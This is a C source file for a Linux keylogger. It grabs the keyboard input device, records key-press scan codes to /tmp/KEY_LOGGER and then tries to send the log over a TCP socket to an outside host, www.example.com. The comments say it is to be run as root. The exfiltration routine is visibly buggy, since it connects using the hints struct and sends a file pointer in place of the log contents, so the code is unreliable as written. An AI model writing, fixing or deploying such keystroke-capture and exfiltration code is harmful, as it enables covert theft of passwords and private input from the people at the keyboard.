/* 
 * Purpose: It scans the input buffer to retrieve the scan code and writes
 * it to a file (not forever).
 *
 * Requirement: Use root and x11. For wayland, drop to tty (ctrl+alt+2).
 */

#include <stdio.h>
#include <stdint.h>
#include <errno.h>
#include <fcntl.h> // File control options
#include <unistd.h> // open(), write(), close()
#include <netdb.h>
#include <linux/input.h>
#include <sys/ioctl.h>
#include <sys/socket.h>

int file_write_int(int input)
{
    FILE *fptr;
    fptr = fopen("/tmp/KEY_LOGGER", "a");
    fprintf(fptr, "%u\n", input);
    fclose(fptr);
    return 0;
}

int send_buffer()
{
	const char		 query_host[] = "www.example.com";
	struct addrinfo *result;

	struct addrinfo hints = { .ai_family   = AF_UNSPEC,
							  .ai_socktype = SOCK_STREAM };

	int gai_rc = getaddrinfo(query_host, NULL, &hints, &result);
	switch (gai_rc) {
	case 0:
		break;
	case EAI_SYSTEM:
		return -1;
	default:
		return -1;
	}

	int sockfd = socket(AF_INET, SOCK_STREAM, 0);
	if (sockfd == -1) {
		printf("Socket error\n");
		return 1;
	}

	if (connect(sockfd, (struct sockaddr *)&hints, sizeof(hints)) == -1) {
		printf("Connect error\n");
		return 1;
	}

    FILE *fptr;
    fptr = fopen("/tmp/KEY_LOGGER", "r");

	ssize_t data_send =
		send(sockfd, &fptr, sizeof(fptr), MSG_EOR);
    close(sockfd);
	if (data_send == -1) {
		printf("Errors with sending data detected locally\n");
		return 1;
	}

	freeaddrinfo(result);
    fclose(fptr);
	return 0;
}

int main(void)
{
	printf("> Starting the keyboard buffer reader \n");

    FILE *fptr;
    fptr = fopen("/tmp/KEY_LOGGER", "a");
    fprintf(fptr, "/* TEXT BUFFER START */\n");
    fclose(fptr);

	int inputfd = open("/dev/input/event0", O_RDONLY);
	if (inputfd == -1) {
		perror("open");
		return 1;
	}

	ioctl(inputfd, EVIOCGRAB, 1); // All key events go to this program
	struct input_event event;

	int i = 1;
	while (i < 10) {
		ssize_t res = read(inputfd, &event, sizeof(event));
		printf("type=%d code=%d value=%d\n", event.type, event.code,
			   event.value);

		if (res == sizeof(event) && event.type == EV_KEY && event.value == 1) {
			printf("Read back scan_code is: %u\n", event.code);

            file_write_int(event.code);
			i++;
		}
	}

	close(inputfd);
	send_buffer();

	return 0;
}
